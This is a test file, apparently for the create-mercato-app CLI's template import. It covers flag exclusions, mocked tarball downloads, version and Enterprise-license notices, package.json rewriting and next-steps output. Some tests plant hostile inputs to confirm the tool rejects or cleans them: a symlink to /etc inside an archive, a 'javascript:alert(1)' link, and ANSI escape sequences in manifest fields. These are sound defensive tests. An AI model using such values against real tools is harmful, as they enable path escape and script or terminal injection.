    [['--template', 'crm', '--experimental-hooks-validator'], /--experimental-hooks-validator is not supported with --template/],
    [['--template', 'https://github.com/acme/app'], /not a URL/],
  ]
  for (const [argv, pattern] of cases) assert.throws(() => flags(argv), pattern, argv.join(' '))
})

test('shouldOfferModulePicker never offers the default picker with --template', () => {
  const options = parseArgs(['my-app', '--template', 'crm']).options
  assert.equal(shouldOfferModulePicker(options, null, true), false)
  assert.equal(shouldOfferModulePicker({ ...options, modulePicker: false }, null, true), false)
  assert.equal(shouldOfferModulePicker(parseArgs(['my-app']).options, null, true), true, 'unchanged without --template')
})

/** Runs `main` in a fresh directory with a mocked fetch, capturing its output. */
async function runMain(argv: string[], fetchImpl: typeof fetch, cwd = scratchDir()) {
  const output: string[] = []
  const originalCwd = process.cwd()
  const originalFetch = globalThis.fetch
  const originalLog = console.log
  globalThis.fetch = fetchImpl
  console.log = (...args: unknown[]) => {
    output.push(args.map((arg) => String(arg)).join(' ').replace(/\u001b\[[0-9;]*m/g, ''))
  }
  process.chdir(cwd)
  try {
    await main(argv)
  } finally {
    process.chdir(originalCwd)
    globalThis.fetch = originalFetch
    console.log = originalLog
  }
  return { cwd, output }
}

test('help documents --template and --keep-name with two examples, and no doc keeps the --app prm example', async () => {
  const noFetch = (async () => {
    throw new Error('help must not fetch')
  }) as typeof fetch
  const { cwd, output } = await runMain(['--help'], noFetch)
  const help = output.join('\n')
  assert.match(help, /^ {2}--template <slug \| owner\/repo>\[#ref\]$/m)
  assert.match(help, /https:\/\/modules\.openmercato\.com\/templates/)
  assert.match(help, /^ {2}--keep-name +With --template, keep the template's package\.json name$/m)
  assert.match(help, /^ {2}npx create-mercato-app my-crm --template crm$/m)
  assert.match(help, /^ {2}npx create-mercato-app my-portal --template some-agency\/b2b-portal#v1\.0\.0$/m)
  assert.match(help, /^ {2}--app <name> /m, '--app stays documented')
  assert.doesNotMatch(help, /--app prm/)
  assert.deepEqual(readdirSync(cwd), [])
  for (const doc of ['README.md', 'AGENTS.md']) {
    assert.doesNotMatch(readFileSync(join(__dirname, '..', '..', '..', doc), 'utf8'), /--app prm/, doc)
  }
})

test('main refuses every exclusion and a bad OM_TEMPLATES_URL before any request or directory', async () => {
  const cases: Array<[string[], RegExp, string?]> = [
    [['--template', 'crm', '--app', 'prm'], /mutually exclusive/],
    [['--template', 'crm', '--app-url', 'https://github.com/acme/app'], /mutually exclusive/],
    [['--template', 'crm', '--modules', 'x'], /--modules and --module-picker are not supported with --template/],
    [['--template', 'crm', '--module-picker'], /--modules and --module-picker are not supported with --template/],
    [['--template', 'crm', '--preset', 'wms'], /--preset wms cannot be combined with --template/],
    [['--template', 'crm', '--agents', 'all'], /--agents is not supported with --template/],
    [['--template', 'crm', '--experimental-hooks-validator'], /--experimental-hooks-validator is not supported with --template/],
    [['--keep-name'], /--keep-name works only with --template/],
    [['--template', 'github.com/acme/app'], /not a URL/],
    [['--template', 'crm'], /OM_TEMPLATES_URL must be an https:\/\//, 'http://example.com/templates.json'],
  ]
  for (const [argv, pattern, templatesUrl] of cases) {
    if (templatesUrl) process.env[TEMPLATES_URL_ENV] = templatesUrl
    const cwd = scratchDir()
    const { fetchImpl, requests } = mockFetch()
    await assert.rejects(runMain(['refused-app', ...argv, '--no-init-git'], fetchImpl, cwd), pattern, argv.join(' '))
    assert.deepEqual(requests, [], argv.join(' '))
    assert.equal(existsSync(join(cwd, 'refused-app')), false, argv.join(' '))
    delete process.env[TEMPLATES_URL_ENV]
  }
})

async function createGitHubStyleTarball(files: Record<string, string>, symlinks: Record<string, string> = {}): Promise<Uint8Array> {
  const dir = scratchDir('om-templates-tarball-')
  const root = join(dir, 'acme-crm-template-2222222')
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true })
    writeFileSync(join(root, path), content)
  }
  for (const [path, target] of Object.entries(symlinks)) {
    mkdirSync(dirname(join(root, path)), { recursive: true })
    symlinkSync(target, join(root, path))
  }
  const archivePath = join(dir, 'archive.tar.gz')
  await tar.c({ cwd: dir, gzip: true, file: archivePath }, ['acme-crm-template-2222222'])
  return new Uint8Array(readFileSync(archivePath))
}

test('main prints owner/repo@sha and its verification before downloading the selected sha', async () => {
  const archive = await createGitHubStyleTarball({ 'package.json': '{"name":"crm-template"}\n', 'src/modules.ts': 'export {}\n' })
  const { fetchImpl, requests } = mockFetch(indexRoute(), tarballRoute('acme/crm-template', SHA_VERIFIED, () => new Response(archive)))
  const { cwd, output } = await runMain(['crm-app', '--template', 'crm', '--skip-agentic-setup', '--no-init-git'], fetchImpl)
  assert.deepEqual(requests.map((request) => request.url), [
    DEFAULT_TEMPLATES_URL,
    NPM_CORE_DIST_TAGS_URL,
    `${API}/repos/acme/crm-template/tarball/${SHA_VERIFIED}`,
  ])
  const headline = output.indexOf(`Template: acme/crm-template@${SHA_VERIFIED} (verified)`)
  assert.ok(headline >= 0, output.join('\n'))
  assert.equal(output[headline + 1], 'Template page: https://modules.openmercato.com/t/acme/crm-template')
  assert.ok(existsSync(join(cwd, 'crm-app', 'src', 'modules.ts')))
  assert.ok(existsSync(join(cwd, 'crm-app', '.mercato', 'generated', 'module-package-sources.css')))
  assert.ok(output.some((line) => line.includes('yarn initialize')), 'imported app next steps')
  assert.ok(!output.some((line) => line.includes('Agent pipeline')), 'no agentic setup for an app template')
})

test('main refuses a template archive with a symbolic link before creating the target directory', SYMLINKS, async () => {
  const archive = await createGitHubStyleTarball({ 'package.json': '{"name":"crm-template"}\n' }, { 'src/escape': '/etc' })
  const { fetchImpl } = mockFetch(indexRoute(), tarballRoute('acme/crm-template', SHA_VERIFIED, () => new Response(archive)))
  const cwd = scratchDir()
  await assert.rejects(
    runMain(['crm-app', '--template', 'crm', '--skip-agentic-setup', '--no-init-git'], fetchImpl, cwd),
    /Archive rejected: "acme-crm-template-2222222\/src\/escape" is a symbolic link\./,
  )
  assert.equal(existsSync(join(cwd, 'crm-app')), false)
})

test('main removes the target directory it created when a template import fails after extraction', async () => {
  const archive = await createGitHubStyleTarball({ 'package.json': '{"name":"crm-template"}\n', 'src/page.tsx.template': '' })
  const { fetchImpl } = mockFetch(indexRoute(), tarballRoute('acme/crm-template', SHA_VERIFIED, () => new Response(archive)))
  const cwd = scratchDir()
  await assert.rejects(
    runMain(['crm-app', '--template', 'crm', '--skip-agentic-setup', '--no-init-git'], fetchImpl, cwd),
    /must be committed source snapshots\. Found \.template files: src[\\/]page\.tsx\.template/,
  )
  assert.equal(existsSync(join(cwd, 'crm-app')), false)
})

test('main refuses a hold slug without creating the target directory', async () => {
  const { fetchImpl, requests } = mockFetch(indexRoute())
  const cwd = scratchDir()
  await assert.rejects(
    runMain(['prm-app', '--template', 'prm', '--no-init-git'], fetchImpl, cwd),
    /on hold.*Reason: The repository has no license yet\./,
  )
  assert.deepEqual(requests.map((request) => request.url), [DEFAULT_TEMPLATES_URL])
  assert.equal(existsSync(join(cwd, 'prm-app')), false)
})

// Compatibility and Enterprise notices

const SHA_UNLISTED = 'abcdef0123456789abcdef0123456789abcdef01'
const stripAnsi = (line: string) => line.replace(/\u001b\[[0-9;]*m/g, '')
const npmRoute = (latest: string): Route => (url) =>
  url === NPM_CORE_DIST_TAGS_URL ? json({ latest, canary: '0.99.0-canary.1' }) : undefined
const npmDown: Route = (url) => {
  if (url === NPM_CORE_DIST_TAGS_URL) throw new TypeError('fetch failed')
  return undefined
}
const lockfile = (core: string, extra = '') => [
  '# This file is generated by running "yarn install" inside your project.',
  '__metadata:',
  '  version: 8',
  '',
  `"@open-mercato/core@npm:^${core}, @open-mercato/core@npm:${core}":`,
  `  version: ${core}`,
  `  resolution: "@open-mercato/core@npm:${core}"`,
  '  languageName: node',
  extra,
].join('\n')
const ENTERPRISE_LOCK = [
  '"@open-mercato/enterprise@npm:0.10.1":',
  '  version: 0.10.1',
  '  resolution: "@open-mercato/enterprise@npm:0.10.1"',
].join('\n')
const appPackageJson = (core = '0.10.0', extra: Record<string, unknown> = {}) =>
  `${JSON.stringify({ name: 'crm-template', private: true, ...extra, dependencies: { '@open-mercato/core': core } }, null, 2)}\n`

/** Runs the template step for one `--template` value against a mocked index, GitHub and npm. */
async function runTemplateStep(
  value: string,
  files: Record<string, string>,
  routes: Route[],
  options: { keepName?: boolean; appName?: string } = {},
) {
  const archive = await createGitHubStyleTarball(files)
  const appName = options.appName ?? 'my-app'
  const targetDir = join(scratchDir(), appName)
  const logs: string[] = []
  const warnings: string[] = []
  const tarballs: Route = (url) => (url.includes('/tarball/') ? new Response(archive) : undefined)
  const { fetchImpl, requests } = mockFetch(indexRoute(), ...routes, tarballs)
  const result = await scaffoldFromTemplate(
    targetDir,
    parseTemplateArg(value),
    { appName, keepName: options.keepName ?? false, indexUrl: DEFAULT_TEMPLATES_URL, packageVersion: '0.10.0' },
    { fetchImpl, timeoutMs: 50, log: (line) => logs.push(stripAnsi(line)), warn: (line) => warnings.push(stripAnsi(line)) },
  )
  return { targetDir, result, logs, warnings, requests }
}

test('lineOf reads major.minor from versions and simple ranges', () => {
  assert.equal(lineOf('0.10.1'), '0.10')
  assert.equal(lineOf('^0.9.4'), '0.9')
  assert.equal(lineOf('~0.9.4'), '0.9')
  assert.equal(lineOf('>=0.9.0 <0.11.0'), '0.9')
  assert.equal(lineOf('0.10.x'), '0.10')
  assert.equal(lineOf('v1.2'), '1.2')
  assert.equal(lineOf('0.11.0-canary.12.abc'), '0.11')
  assert.equal(lineOf('0.x'), null)
  assert.equal(lineOf('workspace:*'), null)
  assert.equal(lineOf('latest'), null)
})

test('a template on the latest stable line prints no compatibility warning', async () => {
  const { warnings, requests } = await runTemplateStep('crm', { 'package.json': appPackageJson(), 'yarn.lock': lockfile('0.10.0') }, [npmRoute('0.10.3')])
  assert.deepEqual(warnings, [])
  assert.equal(requests.filter((request) => request.url === NPM_CORE_DIST_TAGS_URL).length, 1, 'npm is read once, without a retry')
  assert.equal(requests.find((request) => request.url === NPM_CORE_DIST_TAGS_URL)?.headers.get('authorization'), null)
})

test('catalog facts win over the downloaded lockfile when they apply to the selected sha', async () => {
  const files = { 'package.json': appPackageJson('0.8.2'), 'yarn.lock': lockfile('0.8.2', ENTERPRISE_LOCK) }
  const current = await runTemplateStep('crm', files, [npmRoute('0.10.0')])
  assert.deepEqual(current.warnings, [], 'the verified facts say 0.10, the lockfile is not read, and their requiresEnterprise is false')

  const newer = await runTemplateStep('crm', files, [npmRoute('0.11.0')])
  assert.deepEqual(newer.warnings, ['Built on Open Mercato 0.10 (from the catalog facts for this commit); the latest stable line is 0.11.'])
})

test('an unlisted repo one line behind takes its line from the lockfile and prints not listed, not verified', async () => {
  const { logs, warnings } = await runTemplateStep(
    'agency/shop',
    { 'package.json': appPackageJson('^0.9.0'), 'yarn.lock': lockfile('0.9.4') },
    [npmRoute('0.10.1'), repoRoute('agency/shop', 'trunk'), commitRoute('agency/shop', 'trunk', SHA_UNLISTED)],
  )
  assert.ok(logs.includes(`Template: agency/shop@${SHA_UNLISTED} (not listed, not verified)`), logs.join('\n'))
  assert.deepEqual(warnings, ['Built on Open Mercato 0.9 (from yarn.lock); the latest stable line is 0.10.'])
})

test('a listed #ref to a sha without catalog facts takes its line from the lockfile', async () => {
  const { logs, warnings } = await runTemplateStep(
    'crm#feature/x',
    { 'package.json': appPackageJson(), 'yarn.lock': lockfile('0.9.1') },
    [npmRoute('0.10.0'), commitRoute('acme/crm-template', 'feature/x', SHA_OTHER)],
  )
  assert.ok(logs.includes(`Template: acme/crm-template@${SHA_OTHER} (not verified, no catalog facts for ${SHA_OTHER})`))
  assert.deepEqual(warnings, ['Built on Open Mercato 0.9 (from yarn.lock); the latest stable line is 0.10.'])
})

test('without yarn.lock the line comes from package.json, then from the manifest', async () => {
  const routes = [npmRoute('0.10.0'), repoRoute('agency/shop'), commitRoute('agency/shop', 'main', SHA_UNLISTED)]
  const fromPackage = await runTemplateStep('agency/shop', { 'package.json': appPackageJson('^0.9.2') }, routes)
  assert.deepEqual(fromPackage.warnings, ['Built on Open Mercato 0.9 (from package.json); the latest stable line is 0.10.'])

  const fromManifest = await runTemplateStep('agency/shop', {
    'package.json': '{"name":"shop"}\n',
    'mercato-template.json': JSON.stringify({ schema: 1, openMercato: '0.8.x' }),
  }, routes)
  assert.deepEqual(fromManifest.warnings, ['Built on Open Mercato 0.8 (from mercato-template.json); the latest stable line is 0.10.'])

  const unknown = await runTemplateStep('agency/shop', { 'package.json': '{"name":"shop"}\n' }, routes)
  assert.deepEqual(unknown.warnings, [
    'Could not check the Open Mercato line of this template. No @open-mercato/core version was found in yarn.lock, package.json or mercato-template.json.',
  ])
})

test('with npm unreachable, catalog linesBehind decides; without catalog facts the line cannot be checked', async () => {
  const listed = await runTemplateStep('b2b-portal', { 'package.json': appPackageJson('0.9.4') }, [npmDown, repoRoute('acme/b2b-portal', 'develop')])
  assert.deepEqual(listed.warnings, [
    'Built on Open Mercato 0.9, 1 line behind the latest stable line.',
    'This template depends on @open-mercato/enterprise, which needs an Open Mercato Enterprise license.',
  ])

  const current = await runTemplateStep('crm', { 'package.json': appPackageJson() }, [npmDown])
  assert.deepEqual(current.warnings, [], 'linesBehind 0 in the facts needs no warning')

  const unlisted = await runTemplateStep(
    'agency/shop',
    { 'package.json': appPackageJson(), 'yarn.lock': lockfile('0.9.4') },
    [npmDown, repoRoute('agency/shop'), commitRoute('agency/shop', 'main', SHA_UNLISTED)],
  )
  assert.deepEqual(unlisted.warnings, [
    'Could not check the Open Mercato line of this template. It is built on 0.9 (from yarn.lock), and the latest stable line could not be read from npm.',
  ])
})

const STOCK_MODULES_TS = readFileSync(join(__dirname, '..', '..', '..', 'template', 'src', 'modules.ts'), 'utf8')
const modulesTs = (body: string) => [
  "type ModuleEntry = { id: string; from?: string }",
  "export const enabledModules: ModuleEntry[] = [",
  "  { id: 'auth', from: '@open-mercato/core' },",
  "]",
  body,
].join('\n')
const ENTERPRISE_NOTICE = 'This template depends on @open-mercato/enterprise, which needs an Open Mercato Enterprise license.'
const UNCONFIRMED_NOTICE =
  'This template depends on @open-mercato/enterprise and may need an Open Mercato Enterprise license. That could not be confirmed: src/modules.ts could not be read for unconditional Enterprise modules.'

test('the stock scaffold gates every Enterprise module behind OM_ENABLE_ENTERPRISE_MODULES', () => {
  const dir = scratchDir()
  mkdirSync(join(dir, 'src'))
  writeFileSync(join(dir, 'src', 'modules.ts'), STOCK_MODULES_TS)
  const registrations = readEnterpriseRegistrations(dir)
  assert.equal(registrations.status, 'read')
  assert.ok(registrations.status === 'read')
  assert.deepEqual(registrations.unconditional, [])
  assert.ok(registrations.conditional.includes('record_locks'), registrations.conditional.join(', '))
  assert.ok(registrations.conditional.includes('sso'), registrations.conditional.join(', '))
})

test('readEnterpriseRegistrations tells unconditional from conditional registrations and refuses what it cannot follow', () => {
  const read = (body: string) => {
    const dir = scratchDir()
    mkdirSync(join(dir, 'src'))
    writeFileSync(join(dir, 'src', 'modules.ts'), modulesTs(body))
    return readEnterpriseRegistrations(dir)
  }
  const entry = (id: string) => `{ id: '${id}', from: '@open-mercato/enterprise' }`
  assert.deepEqual(read(''), { status: 'read', unconditional: [], conditional: [] })
  assert.deepEqual(read(`// ${entry('commented')}\nenabledModules.push(${entry('record_locks')})`), {
    status: 'read',
    unconditional: ['record_locks'],
    conditional: [],
  })
  assert.deepEqual(
    read(`enabledModules.push({ id: 'base', from: '@open-mercato/core' }, ${entry('second_push')})`),
    { status: 'read', unconditional: ['second_push'], conditional: [] },
  )
  assert.deepEqual(
    read([
      "const on = process.env.OM_ENABLE_ENTERPRISE_MODULES === 'true'",
      `if (on) { enabledModules.push(${entry('if_then')}) } else { enabledModules.push(${entry('if_else')}) }`,
      `enabledModules.push(...(on ? [${entry('ternary')}] : []))`,
      `on && enabledModules.push(${entry('and')})`,
    ].join('\n')),
    { status: 'read', unconditional: [], conditional: ['if_then', 'if_else', 'ternary', 'and'] },
  )
  for (const unreadable of [
    `function add() { enabledModules.push(${entry('in_function')}) }`,
    `for (const id of ['a']) enabledModules.push(${entry('in_loop')})`,
    "enabledModules.push(...enterpriseEntries)\nconst pkg = '@open-mercato/enterprise'",
    `const later = [${entry('kept_aside')}]\nif (process.env.OM_X) enabledModules.push(...later)`,
    "enabledModules.push({ id: moduleId, from: '@open-mercato/enterprise' })",
    `if (${entry('in_condition')}.id) {}`,
  ]) {
    assert.deepEqual(read(unreadable), { status: 'unreadable' }, unreadable)
  }
  assert.deepEqual(readEnterpriseRegistrations(scratchDir()), { status: 'unreadable' }, 'no src/modules.ts')
})

test('enterpriseNotice prints only safe module ids from an archive', () => {
  assert.equal(
    enterpriseNotice({ source: 'app', dependency: true, registrations: { status: 'read', unconditional: ['sso', 'record_locks'], conditional: [] } }),
    'This template registers Enterprise modules on every start (sso, record_locks), which need an Open Mercato Enterprise license.',
  )
  assert.equal(
    enterpriseNotice({ source: 'app', dependency: true, registrations: { status: 'read', unconditional: ['x\u001b[31m'], conditional: [] } }),
    'This template registers Enterprise modules on every start, which need an Open Mercato Enterprise license.',
  )
  assert.equal(enterpriseNotice({ source: 'catalog', requiresEnterprise: true }), ENTERPRISE_NOTICE)
  assert.equal(enterpriseNotice({ source: 'catalog', requiresEnterprise: false }), null)
})

test('without catalog facts the Enterprise notice keys on unconditional registrations, never on the dependency alone', async () => {
  const routes = [npmRoute('0.10.0'), repoRoute('agency/shop'), commitRoute('agency/shop', 'main', SHA_UNLISTED)]
  const enterpriseLock = { 'package.json': appPackageJson(), 'yarn.lock': lockfile('0.10.0', ENTERPRISE_LOCK) }

  const stock = await runTemplateStep('agency/shop', { ...enterpriseLock, 'src/modules.ts': STOCK_MODULES_TS }, routes)
  assert.deepEqual(stock.warnings, [], 'the stock scaffold depends on @open-mercato/enterprise behind OM_ENABLE_ENTERPRISE_MODULES')

  const dependencyOnly = await runTemplateStep('agency/shop', { ...enterpriseLock, 'src/modules.ts': modulesTs('') }, routes)
  assert.deepEqual(dependencyOnly.warnings, [], 'a dependency with no registered Enterprise module is not marked')

  const unconditional = await runTemplateStep('agency/shop', {
    ...enterpriseLock,
    'src/modules.ts': modulesTs("enabledModules.push({ id: 'record_locks', from: '@open-mercato/enterprise' })"),
  }, routes)
  assert.deepEqual(unconditional.warnings, [
    'This template registers Enterprise modules on every start (record_locks), which need an Open Mercato Enterprise license.',
  ])

  const unreadable = await runTemplateStep('agency/shop', {
    'package.json': appPackageJson('0.10.0', { devDependencies: { '@open-mercato/enterprise': '0.10.0' } }),
    'src/modules.ts': modulesTs("function later() { enabledModules.push({ id: 'sso', from: '@open-mercato/enterprise' }) }"),
  }, routes)
  assert.deepEqual(unreadable.warnings, [UNCONFIRMED_NOTICE], 'an unfollowed registration is reported as unconfirmed, not asserted')

  const noModulesFile = await runTemplateStep('agency/shop', enterpriseLock, routes)
  assert.deepEqual(noModulesFile.warnings, [UNCONFIRMED_NOTICE])

  const lockWithout = await runTemplateStep('agency/shop', {
    'package.json': appPackageJson('0.10.0', { devDependencies: { '@open-mercato/enterprise': '0.10.0' } }),
    'yarn.lock': lockfile('0.10.0'),
  }, routes)
  assert.deepEqual(lockWithout.warnings, [], 'yarn.lock decides the dependency when it exists')

  const fromFacts = await runTemplateStep('b2b-portal', { 'package.json': appPackageJson('0.10.0') }, [npmRoute('0.9.0'), repoRoute('acme/b2b-portal')])
  assert.deepEqual(fromFacts.warnings, [ENTERPRISE_NOTICE], 'catalog facts decide alone')
})

test('compatibilityNotice compares lines and names the source', () => {
  assert.equal(compatibilityNotice({ pinned: { line: '0.10', source: 'yarn.lock' }, latestLine: '0.10', linesBehind: null }), null)
  assert.equal(
    compatibilityNotice({ pinned: { line: '0.11', source: 'package.json' }, latestLine: '0.10', linesBehind: null }),
    'Built on Open Mercato 0.11 (from package.json); the latest stable line is 0.10.',
  )
  assert.equal(
    compatibilityNotice({ pinned: { line: '0.8', source: 'catalog' }, latestLine: null, linesBehind: 2 }),
    'Built on Open Mercato 0.8, 2 lines behind the latest stable line.',
  )
  assert.match(
    compatibilityNotice({ pinned: { line: '0.8', source: 'catalog' }, latestLine: null, linesBehind: null }) ?? '',
    /^Could not check the Open Mercato line of this template\. It is built on 0\.8 \(from the catalog facts for this commit\)/,
  )
})

// Finalizing: manifest removal, name rewrite, provenance

test('finalizing rewrites the name, adds provenance as the last key and removes the manifest', async () => {
  const packageJson = `${JSON.stringify({ name: 'crm-template', version: '1.2.0', private: true, scripts: { dev: 'mercato dev' }, dependencies: { '@open-mercato/core': '0.10.0' } }, null, 4)}\n`
  const manifest = {
    schema: 1,
    name: 'crm-template',
    openMercato: '0.10.x',
    env: [{ name: 'OPENAI_API_KEY', description: 'Used by the AI assistant.', link: 'https://platform.openai.com/api-keys' }],
    modules: [{ id: 'customers', from: '@open-mercato/core' }],
    createdWith: { tool: 'create-mercato-template', version: '0.1.0' },
  }
  const { targetDir, result } = await runTemplateStep('crm', {
    'package.json': packageJson,
    'mercato-template.json': JSON.stringify(manifest, null, 2),
    '.env.example': 'DATABASE_URL=\nOPENAI_API_KEY=\n',
    'src/modules.ts': 'export {}\n',
  }, [npmRoute('0.10.0')], { appName: 'my-crm' })

  const raw = readFileSync(join(targetDir, 'package.json'), 'utf8')
  const pkg = JSON.parse(raw)
  assert.deepEqual(Object.keys(pkg), ['name', 'version', 'private', 'scripts', 'dependencies', 'openMercatoTemplate'])
  assert.equal(pkg.name, 'my-crm')
  assert.deepEqual(pkg.openMercatoTemplate, { repo: 'acme/crm-template', ref: 'main', sha: SHA_VERIFIED })
  assert.ok(raw.startsWith('{\n    "name": "my-crm",\n'), 'four-space indentation kept')
  assert.ok(raw.endsWith('}\n'), 'trailing newline kept')
  assert.equal(existsSync(join(targetDir, 'mercato-template.json')), false)
  assert.equal(readFileSync(join(targetDir, 'src', 'modules.ts'), 'utf8'), 'export {}\n', 'other files untouched')
  assert.ok(existsSync(join(targetDir, '.mercato', 'generated', 'module-package-sources.css')))
  assert.deepEqual(result, {
    appName: 'my-crm',
    hasEnvExample: true,
    envKeys: [{ name: 'OPENAI_API_KEY', description: 'Used by the AI assistant.', link: 'https://platform.openai.com/api-keys' }],
    provenance: { repo: 'acme/crm-template', ref: 'main', sha: SHA_VERIFIED },
    startup: 'manual',
    hasDockerCompose: false,
  })
})

test('--keep-name keeps the template package name and still records provenance', async () => {
  const { targetDir } = await runTemplateStep('crm', { 'package.json': appPackageJson() }, [npmRoute('0.10.0')], { keepName: true })
  const pkg = JSON.parse(readFileSync(join(targetDir, 'package.json'), 'utf8'))
  assert.equal(pkg.name, 'crm-template')
  assert.equal(pkg.openMercatoTemplate.sha, SHA_VERIFIED)
})

test('provenance records #ref, the entry ref or the resolved default branch, and the repo as listed or typed', async () => {
  const provenanceOf = (targetDir: string) => JSON.parse(readFileSync(join(targetDir, 'package.json'), 'utf8')).openMercatoTemplate
  const files = { 'package.json': appPackageJson() }

  const withRef = await runTemplateStep('Acme/CRM-Template#v1.0.0', files, [npmRoute('0.10.0'), commitRoute('acme/crm-template', 'v1.0.0', SHA_VERIFIED)])
  assert.deepEqual(provenanceOf(withRef.targetDir), { repo: 'acme/crm-template', ref: 'v1.0.0', sha: SHA_VERIFIED })

  const noEntryRef = await runTemplateStep('b2b-portal', files, [npmRoute('0.10.0'), repoRoute('acme/b2b-portal', 'develop')])
  assert.deepEqual(provenanceOf(noEntryRef.targetDir), { repo: 'acme/b2b-portal', ref: 'develop', sha: SHA_B2B })

  const unlisted = await runTemplateStep('Agency/Shop', files, [npmRoute('0.10.0'), repoRoute('Agency/Shop', 'trunk'), commitRoute('Agency/Shop', 'trunk', SHA_UNLISTED)])
  assert.deepEqual(provenanceOf(unlisted.targetDir), { repo: 'Agency/Shop', ref: 'trunk', sha: SHA_UNLISTED })

  const branchUnreadable = await runTemplateStep('b2b-portal', files, [npmRoute('0.10.0'), (url) => (url === `${API}/repos/acme/b2b-portal` ? json({}, 500) : undefined)])
  assert.deepEqual(provenanceOf(branchUnreadable.targetDir), { repo: 'acme/b2b-portal', ref: SHA_B2B, sha: SHA_B2B }, 'the sha stands in for an unreadable default branch')
})

test('finalizeTemplateApp keeps tabs, CRLF, a missing trailing newline and a BOM, and replaces inherited provenance', () => {
  const dir = scratchDir()
  const raw = '﻿{\r\n\t"private": true,\r\n\t"openMercatoTemplate": {\r\n\t\t"repo": "first/template",\r\n\t\t"ref": "main",\r\n\t\t"sha": "x"\r\n\t},\r\n\t"scripts": {}\r\n}'
  writeFileSync(join(dir, 'package.json'), raw)
  const result = finalizeTemplateApp(dir, { appName: 'my-app', keepName: false, provenance: { repo: 'acme/app', ref: 'main', sha: SHA_SOURCE } })
  assert.deepEqual(result, { manifest: { status: 'absent' }, notices: [] })
  const written = readFileSync(join(dir, 'package.json'), 'utf8')
  assert.equal(
    written,
    `﻿{\r\n\t"name": "my-app",\r\n\t"private": true,\r\n\t"scripts": {},\r\n\t"openMercatoTemplate": {\r\n\t\t"repo": "acme/app",\r\n\t\t"ref": "main",\r\n\t\t"sha": "${SHA_SOURCE}"\r\n\t}\r\n}`,
  )
})

test('finalizeTemplateApp fails on a missing or broken package.json', () => {
  const options = { appName: 'my-app', keepName: false, provenance: { repo: 'acme/app', ref: 'main', sha: SHA_SOURCE } }
  const missing = scratchDir()
  assert.throws(() => finalizeTemplateApp(missing, options), /has no package\.json at its root/)
  const broken = scratchDir()
  writeFileSync(join(broken, 'package.json'), '{"name": ')
  assert.throws(() => finalizeTemplateApp(broken, options), /package\.json of the app template is not valid JSON/)
  const array = scratchDir()
  writeFileSync(join(array, 'package.json'), '[]')
  assert.throws(() => finalizeTemplateApp(array, options), /not a JSON object/)
})

test('a broken, schema 2 or oversized manifest is removed unread with a notice', () => {
  const options = { appName: 'my-app', keepName: false, provenance: { repo: 'acme/app', ref: 'main', sha: SHA_SOURCE } }
  const cases: Array<[string, string]> = [
    ['{"schema": 1, "env": [', 'it is not valid JSON'],
    [JSON.stringify({ schema: 2, env: [{ name: 'SECRET_KEY', description: 'x' }] }), 'its schema (2) is not 1'],
    [JSON.stringify({ env: [] }), 'its schema (missing) is not 1'],
    [JSON.stringify({ schema: 1, padding: 'x'.repeat(256 * 1024) }), 'it is larger than 256 KiB'],
  ]
  for (const [content, reason] of cases) {
    const dir = scratchDir()
    writeFileSync(join(dir, 'package.json'), '{"name":"t"}\n')
    writeFileSync(join(dir, 'mercato-template.json'), content)
    const result = finalizeTemplateApp(dir, options)
    assert.deepEqual(result.manifest, { status: 'invalid', reason }, reason)
    assert.deepEqual(result.notices, [`mercato-template.json was not read because ${reason}. It was removed, so no declared env keys are shown.`])
    assert.equal(existsSync(join(dir, 'mercato-template.json')), false, reason)
  }
})

test('readTemplateManifest keeps valid env keys once, cleans control characters and ignores unknown fields', () => {
  const dir = scratchDir()
  writeFileSync(join(dir, 'mercato-template.json'), JSON.stringify({
    schema: 1,
    openMercato: '0.10.x',
    future: { anything: true },
    env: [
      { name: 'OPENAI_API_KEY', description: 'Used by\u001b[2J the AI assistant.' },
      { name: 'OPENAI_API_KEY', description: 'duplicate' },
      { name: 'not valid', description: 'spaces' },
      { name: '', description: 'empty' },
      { description: 'no name' },
      'STRING_ONLY',
      { name: 'STRIPE_KEY', description: 'Stripe.', link: 'https://dashboard.stripe.com' },
    ],
  }))
  assert.deepEqual(readTemplateManifest(dir), {
    status: 'ok',
    openMercato: '0.10.x',
    env: [
      { name: 'OPENAI_API_KEY', description: 'Used by [2J the AI assistant.' },
      { name: 'STRIPE_KEY', description: 'Stripe.', link: 'https://dashboard.stripe.com' },
    ],
  })
  assert.equal(existsSync(join(dir, 'mercato-template.json')), true, 'reading does not remove the file')
})

// Next steps

const NEXT_STEPS_PROVENANCE = { repo: 'acme/crm-template', ref: 'main', sha: SHA_VERIFIED }
const NEXT_STEPS_KEYS = [
  { name: 'OPENAI_API_KEY', description: 'Used by the AI assistant.', link: 'https://platform.openai.com/api-keys' },
  { name: 'S3_BUCKET', description: 'Bucket for uploads.', link: 'javascript:alert(1)' },
]
const KEY_LINES = [
  '  # Fill in the keys this template declares:',
  '  #   OPENAI_API_KEY  Used by the AI assistant.  https://platform.openai.com/api-keys',
  '  #   S3_BUCKET       Bucket for uploads.',
]
const FOOTER_LINES = [
  '',
  `Created from the app template acme/crm-template@${SHA_VERIFIED} (recorded in package.json "openMercatoTemplate").`,
  'If you want agentic tooling in the app later, run `yarn mercato agentic:init` inside it.',
  '',
]

const ENV_COPY = [
  '  cp .env.example .env',
  '  # TENANT_DATA_ENCRYPTION_FALLBACK_KEY stays empty in the copy; on a fresh database setup/initialize generates it (keep it).',
]

function nextStepsLines(overrides: Partial<TemplateNextStepsInput>): string[] {
  const lines: string[] = []
  printTemplateImportNextSteps({
    appName: 'my-app',
    hasEnvExample: true,
    envKeys: [],
    provenance: NEXT_STEPS_PROVENANCE,
    startup: 'manual',
    hasDockerCompose: false,
    ...overrides,
  }, (line) => lines.push(stripAnsi(line)))
  return lines
}

test('next steps without setup print cp .env.example .env, the declared keys, yarn install, initialize and dev', () => {
  const manual = ['  yarn install', '  yarn initialize', '  yarn dev']
  assert.deepEqual(nextStepsLines({ envKeys: NEXT_STEPS_KEYS }), [
    'Next steps:', '', '  cd my-app', ...ENV_COPY, ...KEY_LINES, ...manual, ...FOOTER_LINES,
  ])
  assert.deepEqual(nextStepsLines({}), ['Next steps:', '', '  cd my-app', ...ENV_COPY, ...manual, ...FOOTER_LINES])
  assert.deepEqual(nextStepsLines({ hasEnvExample: false }), ['Next steps:', '', '  cd my-app', ...manual, ...FOOTER_LINES])
})

test('next steps for an infra-aware template print yarn setup and copy .env.example only when keys are declared', () => {
  const setup = [
    '  yarn setup',
    '  # Checks Docker, starts PostgreSQL, Redis and Meilisearch and waits until they are healthy,',
